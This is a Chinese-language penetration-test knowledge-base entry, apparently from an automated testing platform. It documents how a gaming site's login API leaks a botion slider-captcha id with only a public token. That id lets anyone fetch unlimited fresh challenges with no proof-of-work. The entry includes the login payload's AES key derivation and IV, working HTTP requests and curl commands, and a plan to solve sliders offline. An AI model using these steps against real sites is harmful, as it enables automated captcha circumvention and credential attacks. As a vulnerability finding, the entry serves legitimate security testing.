# 结论

`POST /hall/api/member/login` 在仅带站点公开 `staticToken`（零账号、零 Cookie）时返回
`HTTP 200 / 94B / {"errorCode":41001124,"code":1124,"msg":"<32位hex>"}`。
该 `msg` 就是本次滑块验证码的 **captcha_id**：前端在 0.5~1s 内拿它去请求验证码供应商
botion 的 `GET https://bcaptcha.botion.com/load?captcha_id=...`，服务端明文回吐完整挑战。

得到的东西：
- `lot_number`（每次不同）
- `captcha_type=slide`、`slice` / `bg` 两张 PNG 路径（可直接下载拼图）
- 缺口纵向坐标 `ypos=21`
- `process_token`、`payload`（base64）、`payload_protocol=1`
- `pow_detail={"version":"1","bits":0,"hashfunc":"md5"}` → **bits=0，客户端无需计算任何工作量证明**

同一 `captcha_id` 反复 `/load` 每次返回全新 `lot_number` + `payload` ⇒ 匿名者可无限、
无偿地批量获取破解滑块所需的全部输入，构成验证码机制的自动化预处理面（captcha-precondition）。

> **重要边界**：这只证明"挑战素材可自由获取 + 无 PoW 阻力"，**不等于登录绕过**。
> 本案例未通过任何一次滑块校验、未取得任何会话
> （浏览器 cookie/localStorage 中 `account_type` 恒 1、`platfromid` 恒 `web_lobby_guest_account`、
> `token` 恒为 staticToken）。不要按"登录绕过/会话接管"上报。

> **对既有条目的更正**：知识库 #559/#589/#572 把该 1124 门记作极验 Geetest；实测供应商为
> **botion**（`bcaptcha.botion.com` / `static.botion.com`）。msg 的 32hex 确为静态常量
> （跨请求甚至跨站点一致），但正因为它静态，才可以直接复用该 id 无限换取新挑战 ——
> 本条目是 #559 的下一步补全，而非重复。

# 前置条件

- `/hall/api` 可达（本案例为站点 api_domain，与主站同后端）
- 出站可访问 `bcaptcha.botion.com` / `static.botion.com`（仅只读取素材）
- **无需账号、无需会话**：只要站点公开 staticToken

# Step 0 — 取公开 staticToken

```http
GET /hall/api/gohal/getSysInfo?siteCode=<sc>&currency=CNY&language=zh&platformType=web HTTP/1.1
Host: <API_HOST>
x-data-mode: plain
```
```json
200 {"code":1, ... ,"data":{"token":"<STATIC_TOKEN>"}}
```
该 token 同时硬编码在前端 bundle 中，不与会话绑定。

# Step 1 — 触发 1124，msg 即 captcha_id

```http
POST /hall/api/member/login HTTP/1.1
Host: <API_HOST>
content-type: application/json
token: <STATIC_TOKEN>
x-data-mode: json_cipher
browserfingerid: ""
x-device: 3-1

{"encryptString":"<base64(AES-128-CBC 密文)>"}
```

内层明文（最小集）：
```json
{"username":"<USER>","userpass":"<PASS>","geeToken":"disabled"}
```

加密参数：
- `key = md5(token + md5(token))[2:18]` —— 取 16 个 hex 字符，**直接作为 16 字节 ASCII 密钥**
- `AES-128-CBC` + `ZeroPadding`
- `IV = "5421698523412578"`（16 字节 ASCII）
- 输出 base64 即为 `encryptString`

响应：
```json
HTTP 200 / 94B
x-env-go-biz-member-center-v2: 0

{"errorCode":41001124,"code":1124,"msg":"cff289689d0273ca771b5c1ef63dc8db","time":1794232290}
```
注意响应头虽声明 `access-control-expose-headers: X-Trace-ID, newjwt, token`，
但 `newjwt` / `token` 并未实际下发 —— 不要据此以为已登录。

**档位分离（排除"统一拦截层伪造 200"）**

| 请求 | 响应 |
|---|---|
| 随机 action | 404 / 9B `Not Found` |
| 内层 DTO 字段异常 | 200 / 65B / code 2006「参数异常」 |
| 密文解析失败 | 200 / 87B 解析包异常档 |
| 缺 userpass | 200 / 1128「密码不能为空」 |
| 双字段齐备 | 200 / **94B / 1124** |

两发独立提交（不同设备 UUID 族、不同 loginId、CELLULAR-4G/3G）均落同一 94B/1124。

# Step 2 — 用 msg 换完整挑战素材（核心）

```bash
curl -sk --noproxy '*' "https://bcaptcha.botion.com/load?captcha_id=<msg>&challenge=$(uuidgen)&client_type=h5&lang=zho&callback=botion_$(date +%s%3N)"
```

```json
HTTP 200 / 2265B JSONP
botion_1794232299889({"status":"success","data":{
  "lot_number":"a0e93c5f333a49b992c3047f1c5490a0",
  "captcha_type":"slide",
  "slice":"pictures/v4_pic/slide_2021_07_14/cartoon4/slide/<hash>.png",
  "bg":"pictures/v4_pic/slide_2021_07_14/cartoon4/bg/<hash>.png",
  "ypos":21,
  "arrow":"arrow_1",
  "js":"/js/bcaptcha.js",
  "css":"/css/bcaptcha.css",
  "static_path":"/v1/static/v1.0.2-449360",
  "gct_path":"/v1/gct/gct4.<hash>.js",
  "show_voice":false,
  "captcha_mode":"adaptive",
  "guard":false,
  "check_device":true,
  "pow_detail":{"version":"1","bits":0,"datetime":"...","hashfunc":"md5"},
  "payload":"AgFD8gWU...WkA==",
  "process_token":"11a42f09...dcff68c5",
  "payload_protocol":1
}})
```

判据（全部满足即成立）：
1. `status=success` 且 `captcha_type=slide`
2. `pow_detail.bits == 0` → 无 PoW 阻力
3. 同一 `captcha_id` **反复 /load 每次返回全新 `lot_number` 与 `payload`** → 素材无限、可反复试
4. `slice` / `bg` 两张图直接下载即可拼出原图与缺口图，`ypos` 直接给出缺口纵坐标

# Step 3 — 滑块 SDK 离线获取（还原拖拽/回填协议）

```bash
curl -sk "https://static.botion.com/v1/static/v1.0.2-449360/js/bcaptcha.js" -o bcaptcha.js
# 200 / 703927B
```
`bcaptcha.botion.com` 根路径返回 403/4547B，但 `/load`、`/js/`、`/css/`、`/gct/` 均正常可达；
静态域无来源限制，可离线分析其拖拽轨迹、加密与回填字段（`lot_number` / `captcha_output` /
`pass_token` / `gen_time` 之类）后再回到 Step 1 的密文包里提交。

# 失败 / 误判排查

| 现象 | 真实原因 |
|---|---|
| 1128「密码不能为空」 | 口令字段名错，真名是 `userpass`（不是 password/passwd） |
| 1128「用户名不能为空」 | 用户名键错，`username`/`account` |
| 1128「短信验证码不能为空」 | 短信码字段真名是 `captcha` |
| 2006「参数异常」 | 内层 DTO 缺必填（部分站点 `os_type` 必填）或密文格式错 |
| 2006「os_type为必填字段」 | 补 `os_type: 3, clientType: ...` |
| `/load` 返回 `status=fail` | captcha_id 拼错 / callback 名与请求不一致 / 该 id 已失效 |
| `/load` 成功但无 `pow_detail` | 供应商版本差异，**不能**据此认定无 PoW，需另行确认 |
| 看到 1124 就认为登录被绕过 | 错。1124 只说明"卡在验证码门"，口令校验从未被执行 |

# 本案例实测证据

- 环境：ARTEX 执行机，2026-11-09 13:51，Playwright + 本机 Chromium（经平台代理 127.0.0.1:8788）
- 原始抓包：`/root/artex/data/tasks/161/i36209/v2_api.json`（35 条）
- Step1 的 `msg` 与 Step2 前端的 `captcha_id` **逐字符一致**（`cff289689d0273ca771b5c1ef63dc8db`）
- 同一 id 多次 /load 各返回全新 `lot_number` + `payload`
- 本轮复核仅读取归档与 botion 公开静态 SDK，未向目标域发新请求，未调用任何 `/verify`

# 适用面

任何使用 botion 滑块验证码（`bcaptcha.botion.com/load` + `pow_detail.bits=0`）的登录/注册/提现前置门。
拿到 captcha_id 后即可离线做模板匹配/缺口定位，把"验证码"降级为纯工程问题；
真正的门槛转移到"服务端是否校验通过产物与 captcha_id / lot_number 的绑定关系"，
这是下一步该测的点（本案例尚未验证）。